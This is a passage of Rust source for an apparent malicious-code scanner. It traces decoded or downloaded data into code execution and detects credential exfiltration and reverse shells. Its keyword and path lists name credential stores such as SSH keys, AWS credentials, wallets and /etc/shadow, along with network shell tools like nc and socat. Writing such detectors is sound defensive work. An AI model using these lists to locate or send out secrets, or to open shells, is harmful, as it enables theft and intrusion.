//! Data flow and obfuscation signals over the token streams of `lex`
//! (EPIC 3, SPEC §14 D0-OBF-*, D0-NET-*, D-026).
//!
//! Sources mark tokens with bits: `DECODE` (a decoder, decompressor, char-code
//! builder or reversal), `DOWNLOAD` (a network read), `CRED` (a credential
//! file name or a whole-environment dump). Assignments carry those bits to
//! names; names carry them on through later assignments (a worklist, so the
//! work is linear in the edges). Sinks are calls that run code or a process
//! (`exec`, `eval`, `Function`, `child_process`, `exec.Command`,
//! `Command::new`, `sh -c`, a pipe into a shell) and calls that send data
//! over the network. A sink whose arguments carry a bit is a signal.
//!
//! Names are file-global, not scoped: a name decoded in one function and run
//! in another counts. Every range scan is charged to a budget proportional
//! to the file; past it the analysis stops with `Budget`, which is ERROR.

use std::collections::HashMap;
use std::sync::LazyLock;

use regex::Regex;

use crate::lex::{self, Kind, Lang, LexError, Tok};

pub(crate) const DECODE: u64 = 1;
pub(crate) const DOWNLOAD: u64 = 2;
pub(crate) const CRED: u64 = 4;
/// Bits 8 and up: one per imported name (`Import::slot`), so a sink knows
/// which import reached it (D0-OBF-005). Past the last slot, names share it.
const FIRST_SLOT: u32 = 8;
const LAST_SLOT: u32 = 63;
const SLOTS: u64 = !0xff;
/// Analysis work allowed per token (one flow pass); past it, `Error::Budget`.
const PER_TOKEN: usize = 64;

/// What one file shows. Offsets are byte offsets of the first occurrence.
#[derive(Default, Debug, Clone)]
pub(crate) struct Signals {
    /// Decoded data reaches code execution (D0-OBF-003).
    pub exec_decoded: Option<usize>,
    /// Downloaded data reaches code execution in a program, or in a shell
    /// command line a program runs (D0-NET-001).
    pub exec_downloaded: Option<usize>,
    /// A shell script runs what it downloads (measured separately).
    pub shell_exec_downloaded: Option<usize>,
    /// Credential files or the whole environment reach a network send.
    pub send_cred: Option<usize>,
    /// Credential reads and a network send in the same file (measurement).
    pub cred_and_net: Option<usize>,
    /// The name of a code-running function, module or command, spelled so a
    /// reader cannot see it (D0-OBF-004).
    pub hidden_name: Option<usize>,
    /// Obfuscator output (D0-OBF-002), with which signature.
    pub obfuscator: Option<(usize, &'static str)>,
    /// A long encoded blob in a string (D0-OBF-001).
    pub blob: Option<usize>,
    /// An exfiltration or raw-IP endpoint (D0-NET-002), with which kind.
    pub endpoint: Option<(usize, &'static str)>,
    /// Decoded data reaches `pickle.loads` (measurement).
    pub pickle_decoded: Option<usize>,
    /// A shell wired to a network connection (D0-NET-001).
    pub reverse_shell: Option<usize>,
    /// Names taken from other modules, by slot (D0-OBF-005).
    pub imports: Vec<Import>,
    /// Top-level names bound to decoded or downloaded data, or functions
    /// that return it, with those bits (D0-OBF-005). `*` stands for the
    /// whole CommonJS `module.exports`.
    pub exports: Vec<(String, u64)>,
    /// Code-execution sinks reached by imported names: offset, slot bits.
    pub sink_slots: Vec<(usize, u64)>,
    /// Modules whose every name this one takes and gives on:
    /// `from .m import *`, `export * from './m'`.
    pub star: Vec<String>,
    /// Largest budget ratio used (measurement).
    pub work: usize,
}

/// A name a file takes from another module (D0-OBF-005).
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Import {
    /// Bit index of its slot.
    pub slot: u32,
    /// The module as written: `.m`, `pkg.m` (Python), `./m` (JavaScript).
    pub module: String,
    /// The name taken from it; `default` for a JavaScript default import.
    pub name: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Error {
    Lex(LexError),
    Budget,
}

fn first(slot: &mut Option<usize>, at: usize) {
    if slot.is_none_or(|o| at < o) {
        *slot = Some(at);
    }
}

/// Analyzes `text` as `lang`.
pub(crate) fn analyze(lang: Lang, text: &str) -> Result<Signals, Error> {
    let toks = lex::tokens(lang, text).map_err(Error::Lex)?;
    let mut a = Analysis::new(lang, toks);
    a.run(2)?;
    Ok(a.sig)
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum SinkKind {
    Exec,
    Pickle,
    Send,
}

struct Sink {
    kind: SinkKind,
    at: usize,
    from: usize,
    to: usize,
    /// For a shell sink: the category of a download that reaches it.
    shell: bool,
}

struct Assign {
    /// Token index and name of each assigned name.
    lhs: Vec<(usize, u32)>,
    /// A declaration (`let`, `const`, `var`, `:=`, Python): the name is new
    /// in its own scope, never an outer one.
    decl: bool,
    /// Bound at the top level: an attribute (`self.p`, `this.p`) belongs to
    /// the object, so every method sees it.
    global: bool,
    /// Where the assignment happens in text order: its first name, or the
    /// opening bracket of a comprehension (its element comes first).
    pos: usize,
    from: usize,
    to: usize,
    /// Bits the names get besides those of the range (an import's slot).
    seed: u64,
}

/// What a file shows of a reverse shell, collected while its calls and
/// commands are read and judged at the end.
#[derive(Default)]
struct Rev {
    /// A network socket is opened (Python, JavaScript, Go, Rust).
    socket: bool,
    /// A shell is started: the first such call.
    spawn: Option<usize>,
    /// Descriptors are wired: `dup2(s.fileno())`, `stdin=s.fileno()`,
    /// `.pipe(`, `cmd.Stdin =`, `from_raw_fd`.
    link: bool,
    /// Shell: `exec N<>/dev/tcp/...` opens a descriptor to the network.
    tcp_fd: bool,
    /// Shell: an interpreter reads or writes a descriptor >= 3.
    fd_interp: Option<usize>,
    /// Shell: per pipeline start, an interpreter reading stdin and whether a
    /// network client is in the same pipeline.
    pipes: HashMap<usize, (Option<usize>, bool)>,
}

/// Scope id of the top level.
const ROOT: u32 = u32::MAX;

struct Analysis<'a> {
    lang: Lang,
    t: Vec<Tok<'a>>,
    /// Matching bracket of an opener (or of a closer), `usize::MAX` if none.
    pair: Vec<usize>,
    bits: Vec<u64>,
    /// Tokens whose data does not reach the value of the expression around
    /// them: the `env` option of a process launch goes to the child, not to
    /// the call's result.
    inert: Vec<bool>,
    names: HashMap<String, u32>,
    /// (token index, name id) of every name reference, by token index.
    refs: Vec<(usize, u32)>,
    sinks: Vec<Sink>,
    assigns: Vec<Assign>,
    /// String tokens a process sink runs, with the language of their code.
    /// Code a process runs, in its language: at a token, with the token's
    /// value or the given text.
    shell_strings: Vec<(usize, Lang, Option<String>)>,
    rev: Rev,
    /// Innermost enclosing opener of each token, `usize::MAX` at the top.
    encl: Vec<usize>,
    /// Function scope of each token (the opener or line that starts it).
    scope: Vec<u32>,
    parent: HashMap<u32, u32>,
    /// Parameters: token index, scope. Bound with no bits, so they hide an
    /// outer name of the same spelling.
    params: Vec<(usize, u32)>,
    /// The name token of a named function scope.
    fname: HashMap<u32, usize>,
    /// The call `(` right after a function expression that is called where
    /// it is written (an IIFE): its return value lands there.
    iife: HashMap<u32, usize>,
    /// `return` expressions (and arrow expression bodies): scope, range.
    rets: Vec<(u32, usize, usize)>,
    /// Module objects: alias name, its token, the module (`import m`,
    /// `const m = require('./m')`, `import * as m`).
    aliases: Vec<(String, usize, String)>,
    next_slot: u32,
    slot_of: HashMap<(String, String), u32>,
    /// Bits of the top-level bindings after the last flow pass.
    root: Vec<(u32, u64)>,
    /// Python: a name bound by `import a.b as n` or `from a import b as n`,
    /// and the dotted name it stands for, so `n.system(...)` is `os.system`.
    py_alias: HashMap<String, Vec<String>>,
    budget: usize,
    spent: usize,
    sig: Signals,
}

const OPENERS: &[&str] = &["(", "[", "{", "$(", "<(", ">("];

fn closes(open: &str, close: &str) -> bool {
    matches!(
        (open, close),
        ("(" | "$(" | "<(" | ">(", ")") | ("[", "]") | ("{", "}")
    )
}

fn base(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

const INTERP: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "ash",
    "mksh",
    "fish",
    "python",
    "python2",
    "python3",
    "perl",
    "ruby",
    "node",
    "nodejs",
    "php",
    "deno",
    "bun",
    "lua",
    "pwsh",
    "powershell",
];

fn is_interp(name: &str) -> bool {
    INTERP.contains(&name)
        || (name.starts_with("python")
            && name[6..].bytes().all(|b| b.is_ascii_digit() || b == b'.'))
}

/// A command interpreter a reverse shell hands to the network.
fn is_shell(name: &str) -> bool {
    matches!(
        name.to_ascii_lowercase().as_str(),
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "ksh"
            | "ash"
            | "mksh"
            | "fish"
            | "csh"
            | "tcsh"
            | "cmd"
            | "cmd.exe"
            | "powershell"
            | "powershell.exe"
            | "pwsh"
            | "pwsh.exe"
    )
}

/// An interpreter flag whose next argument is code.
fn is_inline_flag(a: &str) -> bool {
    matches!(
        a,
        "-c" | "-e" | "-r" | "-p" | "--eval" | "--print" | "-Command" | "-EncodedCommand" | "-enc"
    ) || (a.starts_with('-') && !a.starts_with("--") && a.len() <= 4 && a.ends_with('c'))
}

/// The language of inline code an interpreter is given, by its name.
fn inline_lang(interp: &str) -> Lang {
    if interp.starts_with("python") {
        Lang::Python
    } else if matches!(interp, "node" | "nodejs" | "deno" | "bun") {
        Lang::Js { jsx: false }
    } else {
        Lang::Shell
    }
}

const SHELL_DANGER: &[&str] = &[
    "eval",
    "exec",
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "php",
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "base64",
    "openssl",
    "xxd",
    "powershell",
    "pwsh",
    "cmd",
    "cmd.exe",
    "source",
];
const PY_DANGER: &[&str] = &[
    "eval",
    "exec",
    "compile",
    "execfile",
    "__import__",
    "system",
    "popen",
    "Popen",
    "check_output",
    "check_call",
    "getoutput",
    "getstatusoutput",
    "spawn",
    "import_module",
    "builtins",
    "__builtins__",
    "subprocess",
    "os",
    "marshal",
    "pickle",
    "loads",
    "b64decode",
    "decompress",
    "urlopen",
    "getattr",
    "globals",
    "__globals__",
    "__code__",
    "__subclasses__",
    "__class__",
    "__base__",
    "__mro__",
    "pty",
    "socket",
];
const JS_DANGER: &[&str] = &[
    "eval",
    "Function",
    "constructor",
    "child_process",
    "exec",
    "execSync",
    "spawn",
    "spawnSync",
    "execFile",
    "execFileSync",
    "fork",
    "vm",
    "runInThisContext",
    "runInNewContext",
    "require",
    "mainModule",
    "process",
    "fromCharCode",
    "atob",
    "Buffer",
    "fetch",
    "XMLHttpRequest",
    "http",
    "https",
    "net",
    "dgram",
    "readFileSync",
    "writeFileSync",
    "_compile",
    "node:child_process",
    "node:vm",
];

/// A credential file or store, by a piece of its path.
const CRED_PATHS: &[&str] = &[
    ".ssh/id_",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    "id_dsa",
    ".aws/credentials",
    ".git-credentials",
    ".netrc",
    ".pypirc",
    ".docker/config.json",
    ".kube/config",
    "Login Data",
    "logins.json",
    "key4.db",
    "cookies.sqlite",
    "wallet.dat",
    "/etc/shadow",
    ".config/gcloud",
    "access_tokens.db",
    ".gnupg/",
];

/// A string naming a credential file or store. A path that starts at `/.`
/// is a URL path or the file system root, not a home directory
/// (`urljoin(site, '/.aws/credentials')` probes a web server).
fn cred_text(v: &str) -> bool {
    v.len() < 4096
        && CRED_PATHS.iter().any(|p| {
            v.match_indices(p)
                .any(|(at, _)| !(p.starts_with('.') && at == 1 && v.starts_with('/')))
        })
}

/// The process environment as an attribute: never a store target, so a
/// write to it does not make every keyed read of it a dump.
fn is_environment(name: &str) -> bool {
    matches!(name, "os.environ" | "process.env" | "environ" | "env")
}

impl<'a> Analysis<'a> {
    fn new(lang: Lang, t: Vec<Tok<'a>>) -> Self {
        let n = t.len();
        Self {
            lang,
            t,
            pair: vec![usize::MAX; n],
            bits: vec![0; n],
            inert: vec![false; n],
            names: HashMap::new(),
            refs: Vec::new(),
            sinks: Vec::new(),
            assigns: Vec::new(),
            shell_strings: Vec::new(),
            rev: Rev::default(),
            encl: vec![usize::MAX; n],
            scope: vec![ROOT; n],
            parent: HashMap::new(),
            params: Vec::new(),
            fname: HashMap::new(),
            iife: HashMap::new(),
            rets: Vec::new(),
            aliases: Vec::new(),
            next_slot: FIRST_SLOT,
            slot_of: HashMap::new(),
            root: Vec::new(),
            py_alias: HashMap::new(),
            budget: PER_TOKEN * n + 100_000,
            spent: 0,
            sig: Signals::default(),
        }
    }

    fn v(&self, i: usize) -> &str {
        self.t.get(i).map_or("", |t| t.value.as_ref())
    }
    fn is(&self, i: usize, kind: Kind, v: &str) -> bool {
        self.t
            .get(i)
            .is_some_and(|t| t.kind == kind && t.value == v)
    }
    fn punct(&self, i: usize, v: &str) -> bool {
        self.is(i, Kind::Punct, v)
    }
    fn ident(&self, i: usize) -> bool {
        self.t.get(i).is_some_and(|t| t.kind == Kind::Ident)
    }
    fn at(&self, i: usize) -> usize {
        self.t.get(i).map_or(0, |t| t.start)
    }
    fn charge(&mut self, n: usize) -> Result<(), Error> {
        self.spent += n;
        if self.spent > self.budget {
            Err(Error::Budget)
        } else {
            Ok(())
        }
    }
    fn name_id(&mut self, s: &str) -> u32 {
        if let Some(&id) = self.names.get(s) {
            return id;
        }
        let id = u32::try_from(self.names.len()).unwrap_or(u32::MAX);
        self.names.insert(s.to_string(), id);
        id
    }

    fn brackets(&mut self) {
        let mut stack: Vec<usize> = Vec::new();
        for i in 0..self.t.len() {
            self.encl[i] = stack.last().copied().unwrap_or(usize::MAX);
            if self.t[i].kind != Kind::Punct {
                continue;
            }
            let v = self.t[i].value.as_ref();
            if v == "`" {
                if stack.last().is_some_and(|&o| self.t[o].value == "`") {
                    let o = stack.pop().unwrap_or(0);
                    self.pair[o] = i;
                    self.pair[i] = o;
                } else {
                    stack.push(i);
                }
            } else if OPENERS.contains(&v) {
                stack.push(i);
            } else if matches!(v, ")" | "]" | "}")
                && let Some(&o) = stack.last()
                && closes(&self.t[o].value, v)
            {
                stack.pop();
                self.pair[o] = i;
                self.pair[i] = o;
            }
        }
    }

    /// End (exclusive) of the expression statement starting at `i`.
    fn stmt_end(&self, i: usize) -> usize {
        let js = matches!(self.lang, Lang::Js { .. });
        let mut j = i;
        while j < self.t.len() {
            let tk = &self.t[j];
            if js && tk.nl && j > i {
                let cont = tk.kind == Kind::Punct
                    && matches!(
                        tk.value.as_ref(),
                        "." | "?." | "+" | "-" | "*" | "||" | "&&" | "??" | "?" | ":" | "=>"
                    );
                if !cont {
                    return j;
                }
            }
            if tk.kind == Kind::Punct {
                match tk.value.as_ref() {
                    ";" | "\n" => return j,
                    "," if js => return j,
                    ")" | "]" | "}" => return j,
                    o if OPENERS.contains(&o) => {
                        let c = self.pair[j];
                        j = if c == usize::MAX { self.t.len() } else { c + 1 };
                        continue;
                    }
                    _ => {}
                }
            }
            j += 1;
        }
        j
    }

    /// The dotted name a call at `(` index `i` calls, and its first token.
    /// A call result as the object (`require('x').exec`) is named by the
    /// module string when the inner call is `require`, `__import__` or
    /// `import_module`, else `()`.
    fn callee(&self, i: usize) -> (Vec<&str>, usize) {
        let mut seg: Vec<&str> = Vec::new();
        if i == 0 {
            return (seg, 0);
        }
        let mut j = i - 1;
        if !self.ident(j) {
            return (seg, i);
        }
        seg.push(self.v(j));
        while j >= 2
            && matches!(self.v(j - 1), "." | "::" | "?.")
            && self.t[j - 1].kind == Kind::Punct
        {
            if self.ident(j - 2) {
                j -= 2;
                seg.push(self.v(j));
                if seg.len() > 6 {
                    break;
                }
            } else if self.punct(j - 2, ")") {
                let o = self.pair[j - 2];
                let module = if o != usize::MAX && o > 0 {
                    let name = self.v(o - 1);
                    if matches!(name, "require" | "__import__" | "import_module")
                        && self.t.get(o + 1).is_some_and(|t| t.kind == Kind::Str)
                    {
                        self.v(o + 1)
                    } else {
                        "()"
                    }
                } else {
                    "()"
                };
                seg.push(module);
                j -= 2;
                break;
            } else {
                break;
            }
        }
        seg.reverse();
        if let Some(full) = seg.first().and_then(|f| self.py_alias.get(*f)) {
            let mut out: Vec<&str> = full.iter().map(String::as_str).collect();
            out.extend(seg.iter().skip(1));
            return (out, j);
        }
        (seg, j)
    }

    /// Python: `import a.b as n`, `from a import b as n` (absolute modules
    /// only), for `callee`.
    fn py_aliases(&mut self) {
        if self.lang != Lang::Python {
            return;
        }
        let n = self.t.len();
        let dotted = |a: &Self, mut k: usize| {
            let mut parts = Vec::new();
            while k < n && a.ident(k) && parts.len() < 8 {
                parts.push(a.v(k).to_string());
                if a.punct(k + 1, ".") {
                    k += 2;
                } else {
                    k += 1;
                    break;
                }
            }
            (parts, k)
        };
        for i in 0..n {
            if !(self.ident(i) && self.stmt_start(i)) {
                continue;
            }
            match self.v(i) {
                "import" => {
                    let mut k = i + 1;
                    loop {
                        let (parts, e) = dotted(self, k);
                        if parts.is_empty() {
                            break;
                        }
                        k = e;
                        if self.v(k) == "as" && self.ident(k + 1) {
                            self.py_alias.insert(self.v(k + 1).to_string(), parts);
                            k += 2;
                        }
                        if !self.punct(k, ",") {
                            break;
                        }
                        k += 1;
                    }
                }
                "from" => {
                    let (module, mut k) = dotted(self, i + 1);
                    if module.is_empty() || self.v(k) != "import" {
                        continue;
                    }
                    k += 1;
                    if self.punct(k, "(") {
                        k += 1;
                    }
                    while self.punct(k, "\n") {
                        k += 1;
                    }
                    while k < n && self.ident(k) {
                        let mut full = module.clone();
                        full.push(self.v(k).to_string());
                        let local = if self.v(k + 1) == "as" && self.ident(k + 2) {
                            k + 2
                        } else {
                            k
                        };
                        self.py_alias.insert(self.v(local).to_string(), full);
                        k = local + 1;
                        while self.punct(k, "\n") {
                            k += 1;
                        }
                        if !self.punct(k, ",") {
                            break;
                        }
                        k += 1;
                        while self.punct(k, "\n") {
                            k += 1;
                        }
                    }
                }
                _ => {}
            }
        }
    }

    fn call_range(&self, i: usize) -> (usize, usize) {
        let c = self.pair[i];
        (i + 1, if c == usize::MAX { self.t.len() } else { c })
    }

    fn sink(&mut self, kind: SinkKind, at: usize, from: usize, to: usize) {
        self.sinks.push(Sink {
            kind,
            at,
            from,
            to,
            shell: false,
        });
    }

    /// The call's arguments start a shell or an interpreter with inline
    /// code: an interpreter name and an inline-code flag among its string
    /// arguments, or `shell=True` / `shell: true`.
    fn shell_launch(&self, from: usize, to: usize) -> bool {
        let to = to.min(self.t.len());
        let strs = || (from..to).filter(|&k| self.t[k].kind == Kind::Str && !self.t[k].part);
        let interp = self.program(from, to).is_some_and(|p| is_interp(&p));
        let flag = strs().any(|k| {
            matches!(
                self.v(k),
                "-c" | "-e"
                    | "-r"
                    | "--eval"
                    | "-lc"
                    | "-ic"
                    | "-xc"
                    | "-ec"
                    | "/c"
                    | "/C"
                    | "-Command"
                    | "-EncodedCommand"
                    | "-enc"
            )
        });
        let shell_kw = (from..to).any(|k| {
            self.v(k) == "shell"
                && matches!(self.v(k + 1), "=" | ":")
                && matches!(self.v(k + 2), "True" | "true")
        });
        (interp && flag) || shell_kw
    }

    /// Queues the call's string arguments for analysis as code: the one
    /// after an interpreter's inline flag in that interpreter's language,
    /// the others as shell command lines.
    /// The program a launch runs: its first string argument, after any
    /// wrapper (`env`, `sudo`, `nohup`, `timeout`...) and the wrapper's own
    /// options; `sys.executable` is Python and `process.execPath` is node.
    /// `None` when the program is a variable.
    fn program(&self, from: usize, to: usize) -> Option<String> {
        let mut wrapped = false;
        for k in from..to {
            let t = &self.t[k];
            let v = t.value.as_ref();
            match t.kind {
                Kind::Str if !t.part => {
                    let b = base(v.trim());
                    if wrapped
                        && (b.starts_with('-')
                            || b.contains('=')
                            || b.bytes().all(|c| c.is_ascii_digit()))
                    {
                        continue;
                    }
                    if matches!(
                        b,
                        "env"
                            | "sudo"
                            | "doas"
                            | "nohup"
                            | "timeout"
                            | "nice"
                            | "ionice"
                            | "stdbuf"
                            | "setsid"
                            | "exec"
                            | "command"
                            | "xargs"
                    ) {
                        wrapped = true;
                        continue;
                    }
                    return Some(b.to_string());
                }
                Kind::Ident if v == "executable" && k >= 2 && self.v(k - 2) == "sys" => {
                    return Some("python".into());
                }
                Kind::Ident if v == "execPath" && k >= 2 && self.v(k - 2) == "process" => {
                    return Some("node".into());
                }
                Kind::Ident if self.punct(k + 1, ".") => {}
                Kind::Punct if matches!(v, "[" | "(" | "{" | "," | "." | "&") => {}
                _ => return None,
            }
        }
        None
    }

    fn shell_strings_in(&mut self, from: usize, to: usize) {
        let mut interp: Option<String> = None;
        let mut after_flag = false;
        for k in from..to.min(self.t.len()) {
            if self.t[k].kind != Kind::Str || self.t[k].part {
                continue;
            }
            let v = self.v(k);
            let lang = match (&interp, after_flag) {
                (Some(i), true) => inline_lang(i),
                _ => Lang::Shell,
            };
            after_flag = interp.is_some() && is_inline_flag(v);
            if is_interp(base(v)) {
                interp = Some(base(v).to_string());
            }
            self.shell_strings.push((k, lang, None));
        }
    }

    /// A string argument in `[from, to)` names a shell.
    fn shell_str_in(&self, from: usize, to: usize) -> bool {
        (from..to.min(self.t.len())).any(|k| {
            self.t[k].kind == Kind::Str && !self.t[k].part && is_shell(base(self.v(k).trim()))
        })
    }

    /// An identifier `name` in `[from, to)`.
    fn ident_in(&self, from: usize, to: usize, name: &str) -> bool {
        (from..to.min(self.t.len())).any(|k| self.t[k].kind == Kind::Ident && self.v(k) == name)
    }

    /// Marks the value of an `env=` keyword or `env:` key among a process
    /// launch's arguments as inert. Only inside a launch: `{env: process.env}`
    /// in a request body is data that is sent.
    fn env_option(&mut self, from: usize, to: usize) {
        let to = to.min(self.t.len());
        let mut k = from;
        while k + 2 < to {
            let key = self.t[k].kind == Kind::Ident && self.v(k) == "env";
            let sep = match self.lang {
                Lang::Python => self.punct(k + 1, "="),
                Lang::Js { .. } => self.punct(k + 1, ":"),
                _ => false,
            };
            if !(key && sep) {
                k += 1;
                continue;
            }
            let mut j = k + 2;
            while j < to && !matches!(self.v(j), "," | ")" | "}" | "]") {
                let close = self.pair[j];
                let end = if close != usize::MAX && close > j {
                    close
                } else {
                    j
                };
                self.inert[j..=end.min(to - 1)].fill(true);
                j = end + 1;
            }
            k = j;
        }
    }

    // ------------------------------------------------------------ calls

    fn calls(&mut self) -> Result<(), Error> {
        for i in 0..self.t.len() {
            if !self.punct(i, "(") {
                continue;
            }
            let (c, start) = self.callee(i);
            if c.is_empty() {
                continue;
            }
            let c: Vec<String> = c.iter().map(|s| (*s).to_string()).collect();
            let last = c.last().map_or("", String::as_str);
            let first = c.first().map_or("", String::as_str);
            let method = start > 0 && matches!(self.v(start - 1), "." | "?." | "::");
            let defined =
                start > 0 && matches!(self.v(start - 1), "def" | "function" | "fn" | "func");
            if defined {
                continue;
            }
            let (from, to) = self.call_range(i);
            // The language handlers scan the argument range: charge it, so
            // nested or unclosed calls stay within the budget (ERROR past it).
            self.charge(to - from)?;
            let name_at = i - 1;
            match self.lang {
                Lang::Python => self.py_call(&c, first, last, method, name_at, from, to),
                Lang::Js { .. } => self.js_call(&c, first, last, method, name_at, from, to),
                Lang::Go => self.go_call(&c, first, last, name_at, from, to),
                Lang::Rust => self.rs_call(&c, last, name_at, i),
                Lang::Shell => {}
            }
            self.charge(1)?;
        }
        Ok(())
    }

    #[allow(clippy::too_many_arguments)]
    fn py_call(
        &mut self,
        c: &[String],
        first: &str,
        last: &str,
        method: bool,
        at: usize,
        from: usize,
        to: usize,
    ) {
        let n = c.len();
        const DEC: &[&str] = &[
            "b64decode",
            "b32decode",
            "b16decode",
            "b85decode",
            "a85decode",
            "decodebytes",
            "decodestring",
            "standard_b64decode",
            "urlsafe_b64decode",
            "unhexlify",
            "a2b_base64",
            "a2b_hex",
            "a2b_uu",
            "fromhex",
            "decompress",
        ];
        if DEC.contains(&last)
            || (first == "marshal" && last == "loads")
            || (first == "codecs" && last == "decode")
            || (n == 1 && last == "chr")
        {
            self.bits[at] |= DECODE;
        }
        let net_obj = matches!(first, "requests" | "httpx" | "urllib3" | "aiohttp");
        if matches!(
            last,
            "urlopen" | "urlretrieve" | "recv" | "recvfrom" | "recv_into"
        ) || (net_obj && n >= 2)
        {
            self.bits[at] |= DOWNLOAD;
        }
        if matches!(
            last,
            "post"
                | "put"
                | "patch"
                | "request"
                | "urlopen"
                | "Request"
                | "sendall"
                | "send"
                | "sendto"
                | "sendmail"
                | "send_message"
                | "upload_file"
                | "upload_fileobj"
                | "put_object"
        ) || (last == "get"
            && n >= 2
            && (net_obj || matches!(first, "session" | "client" | "http")))
        {
            self.sink(SinkKind::Send, at, from, to);
        }
        let builtin = matches!(first, "builtins" | "__builtins__");
        let code = matches!(last, "exec" | "eval" | "execfile" | "compile")
            && ((n == 1 && !method) || (n == 2 && builtin));
        // A command string the shell runs.
        let shell_cmd = (first == "os" && n == 2 && matches!(last, "system" | "popen"))
            || (n == 1
                && !method
                && matches!(last, "system" | "popen" | "getoutput" | "getstatusoutput"))
            || (n == 2
                && matches!(
                    (first, last),
                    ("subprocess" | "commands", "getoutput" | "getstatusoutput")
                ));
        // A program with arguments: code only when it is a shell or an
        // interpreter given inline code, or `shell=True`.
        let program = (first == "os"
            && n == 2
            && (last.starts_with("exec")
                || last.starts_with("spawn")
                || last.starts_with("posix_spawn")))
            || (first == "subprocess"
                && n == 2
                && matches!(
                    last,
                    "run" | "call" | "Popen" | "check_output" | "check_call"
                ))
            || (n == 1 && !method && matches!(last, "Popen" | "check_output" | "check_call"))
            || (n == 2 && first == "pty" && last == "spawn");
        let runs = shell_cmd || (program && self.shell_launch(from, to));
        if shell_cmd || program {
            self.env_option(from, to);
        }
        // Reverse shell pieces.
        if (first == "socket"
            && matches!(
                last,
                "socket" | "create_connection" | "fromfd" | "socketpair"
            ))
            || (n == 1 && last == "create_connection")
        {
            self.rev.socket = true;
        }
        if (shell_cmd || program) && self.shell_str_in(from, to) {
            crate::code::first(&mut self.rev.spawn, at);
        }
        if (last == "dup2" || program) && self.ident_in(from, to, "fileno") {
            self.rev.link = true;
        }
        // `Popen([...], stdin=s, stdout=s)`: a launch wired to an object.
        if program
            && (from..to.min(self.t.len())).any(|k| {
                self.ident(k)
                    && matches!(self.v(k), "stdin" | "stdout" | "stderr")
                    && self.punct(k + 1, "=")
                    && self.ident(k + 2)
                    && !matches!(self.v(k + 3), "." | "(")
                    && !matches!(self.v(k + 2), "None" | "PIPE" | "DEVNULL" | "STDOUT")
            })
        {
            self.rev.link = true;
        }
        if code || runs || last == "FunctionType" {
            self.sink(SinkKind::Exec, at, from, to);
        }
        if runs {
            self.shell_strings_in(from, to);
        }
        if matches!(
            first,
            "pickle" | "cPickle" | "dill" | "cloudpickle" | "_pickle"
        ) && matches!(last, "loads" | "load")
        {
            self.sink(SinkKind::Pickle, at, from, to);
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn js_call(
        &mut self,
        c: &[String],
        first: &str,
        last: &str,
        method: bool,
        at: usize,
        from: usize,
        to: usize,
    ) {
        let n = c.len();
        if matches!(
            last,
            "atob"
                | "fromCharCode"
                | "fromCodePoint"
                | "unescape"
                | "inflateSync"
                | "inflateRawSync"
                | "gunzipSync"
                | "unzipSync"
                | "brotliDecompressSync"
                | "decompressSync"
        ) {
            self.bits[at] |= DECODE;
        }
        if first == "Buffer" && last == "from" {
            let enc = (from..to.min(self.t.len())).any(|k| {
                self.t[k].kind == Kind::Str
                    && matches!(self.t[k].value.as_ref(), "base64" | "hex" | "base64url")
            });
            if enc {
                self.bits[at] |= DECODE;
            }
        }
        let net_obj = matches!(
            first,
            "http"
                | "https"
                | "axios"
                | "got"
                | "needle"
                | "superagent"
                | "undici"
                | "$"
                | "jQuery"
        );
        if (n == 1 && matches!(last, "fetch" | "axios" | "got"))
            || (n == 2
                && net_obj
                && matches!(
                    last,
                    "get" | "request" | "post" | "ajax" | "getScript" | "fetch"
                ))
            || (n == 2 && matches!(first, "window" | "globalThis" | "self") && last == "fetch")
        {
            self.bits[at] |= DOWNLOAD;
        }
        if matches!(
            last,
            "fetch" | "sendBeacon" | "post" | "put" | "patch" | "request" | "send" | "axios"
        ) || (first == "dns" && (last.starts_with("resolve") || last == "lookup"))
            || (last == "get" && net_obj)
        {
            self.sink(SinkKind::Send, at, from, to);
        }
        let global = matches!(
            first,
            "window" | "globalThis" | "global" | "self" | "top" | "parent" | "frames"
        );
        let code = (last == "eval" && ((n == 1 && !method) || (n == 2 && global)))
            || (last == "Function" && (n == 1 || (n == 2 && global)))
            || matches!(
                last,
                "runInThisContext"
                    | "runInNewContext"
                    | "runInContext"
                    | "compileFunction"
                    | "_compile"
            )
            || (last == "Script" && (n == 2 || self.v(at.saturating_sub(1)) == "new"))
            || (n == 1 && last == "import");
        let cp_obj = matches!(
            first,
            "child_process" | "node:child_process" | "cp" | "childProcess" | "child" | "proc"
        );
        let shell_cmd =
            matches!(last, "execSync") || (last == "exec" && (cp_obj || (n == 1 && !method)));
        let program = matches!(
            last,
            "execFileSync" | "spawnSync" | "execFile" | "spawn" | "fork"
        );
        let runs = shell_cmd || (program && self.shell_launch(from, to));
        if shell_cmd || program {
            self.env_option(from, to);
        }
        if matches!(first, "net" | "tls" | "node:net" | "node:tls")
            && matches!(last, "Socket" | "connect" | "createConnection")
        {
            self.rev.socket = true;
        }
        if (shell_cmd || program) && self.shell_str_in(from, to) {
            crate::code::first(&mut self.rev.spawn, at);
        }
        if (n >= 2 || method) && last == "pipe" {
            self.rev.link = true;
        }
        if code || runs {
            self.sink(SinkKind::Exec, at, from, to);
        }
        if runs {
            self.shell_strings_in(from, to);
        }
        if matches!(last, "setTimeout" | "setInterval") && n == 1 {
            // Only a string (or a decoded or tainted value) as the first
            // argument is code; a function is not.
            let f = from;
            let fn_arg = self.v(f) == "function"
                || self.v(f) == "async"
                || (self.punct(f, "(") && {
                    let c2 = self.pair[f];
                    c2 != usize::MAX && self.punct(c2 + 1, "=>")
                })
                || (self.ident(f) && self.punct(f + 1, "=>"));
            // A bare name or member chain (`tick`, `l.unload`) is a function
            // passed by reference: Node refuses a string there, and only a
            // browser would run one (SPEC 14 gaps).
            let mut k = f;
            while self.ident(k) && matches!(self.v(k + 1), "." | "?.") {
                k += 2;
            }
            let reference = self.ident(k) && matches!(self.v(k + 1), "," | ")");
            if !fn_arg && !reference {
